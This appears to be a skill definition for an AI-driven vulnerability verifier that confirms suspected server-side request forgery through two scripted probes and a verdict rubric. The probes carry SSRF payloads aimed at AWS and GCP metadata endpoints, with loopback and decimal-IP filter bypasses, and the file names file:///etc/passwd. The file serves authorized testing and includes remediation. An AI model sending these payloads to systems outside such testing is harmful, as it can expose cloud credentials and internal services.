---
id: ssrf
name: SSRF
triggers:
  finding_types:
    - server_side_request_forgery
  url_patterns:
    - "*\\?*(url|uri|fetch|webhook|target|callback|dest|source|image|avatar)=*"
    - "*/proxy*"
    - "*/fetch*"
    - "*/webhook*"
  owasp_categories:
    - "API7:2023 - Server Side Request Forgery"
  keywords:
    - ssrf
    - cloud_misconfig
    - oast
    - metadata
    - "169.254"
    - internal service
---

# SSRF

## Applies when
- candidate.type ∈ {server_side_request_forgery}
- candidate.owasp_category = API7:2023 - Server Side Request Forgery
- candidate.url carries a URL/fetch parameter (`url`, `uri`, `fetch`, `webhook`, `target`, `callback`, `dest`, `source`, `image`, `avatar`) — matched by `triggers.url_patterns` in the frontmatter.

## Required evidence
- OOB callback (DNS/HTTP hit on a collaborator URL) — strongest signal.
- Definitive internal-only response: AWS IMDS `ami-id` / `instance-id`, GCP metadata signature, internal-only service reachable from the target but not from the public internet.
- Body markers: `ami-id`, `instance-id`, `meta-data`, `computeMetadata/v1`, `AccessKeyId`.
- Per SYSTEM_PROMPT rule 3 SSRF branch: "a 200 with a diverted URL is weak" — a generic 200 indistinguishable from the public-URL baseline does NOT prove SSRF.
- Avoid mass internal scanning — one or two metadata endpoints is enough; stay in scope.

## Probe recipe examples (≤ 2 rounds)

### Round 1 — internal / metadata payload
```python
http_request(
    method="POST",
    url=candidate.url,
    headers={"Content-Type": "application/json"},
    body='{"webhook":"http://169.254.169.254/latest/meta-data/"}',
    authenticated=True,
    token_name="default",
)
```

Variants for cloud and IPv6 bypasses:
```python
# GCP metadata (requires Metadata-Flavor: Google header — set via the request body if the API forwards headers)
body='{"url":"http://metadata.google.internal/computeMetadata/v1/"}'

# IPv6 loopback
body='{"url":"http://[::1]/"}'

# Decimal IP encoding of 169.254.169.254 → http://2852039166/
body='{"url":"http://2852039166/latest/meta-data/"}'
```

What to look for in the response body or any callback: `ami-id`, `instance-id`, `meta-data`, GCP compute metadata fields, internal service signatures — NOT just a generic 200.

### Round 2 — negative control (public URL)
```python
http_request(
    method="POST",
    url=candidate.url,
    headers={"Content-Type": "application/json"},
    body='{"webhook":"http://example.com/"}',
    authenticated=True,
    token_name="default",
)
```

A working negative control returns a generic 200 (or a benign response). If R1 also returns a generic 200 indistinguishable from R2, the finding is weak — downgrade to `inconclusive`.

## Token capture
Not required for this skill — the probe URLs are server-side, not authenticated as the LLM.

## Decision shortcut
- R1 returns internal-only content (metadata, internal service signature, OAST callback fires) → `submit_verdict(verdict="confirmed", …)`
- R1 returns a generic 200 indistinguishable from R2 → `submit_verdict(verdict="inconclusive", rationale="URL fetched but no internal-only marker; weak SSRF signal, needs OAST", …)`
- R1 returns 400 / 403 / blocked by URL allowlist → `submit_verdict(verdict="rejected", …)`
- Both return identical public content with no differential → `submit_verdict(verdict="inconclusive", …)`

## Out of scope
- File scheme reads (`file:///etc/passwd`) — route to the `path-traversal` skill (file-content markers are the evidence).
- Blind SSRF without OAST infrastructure — no OOB tool exists in `tools.py`. Mark `inconclusive`, recommend OAST escalation.
- Open redirect landing on internal services — different finding type (`security_misconfiguration`); the redirect itself is the bug, not the server-side fetch.

## Remediation Summary
- Host/scheme allowlist; block link-local (169.254.0.0/16) and loopback ranges.
- IMDSv2 (require `X-aws-ec2-metadata-token` header) on cloud workloads.
- Resolve hostnames BEFORE checking the allowlist to prevent DNS rebinding.
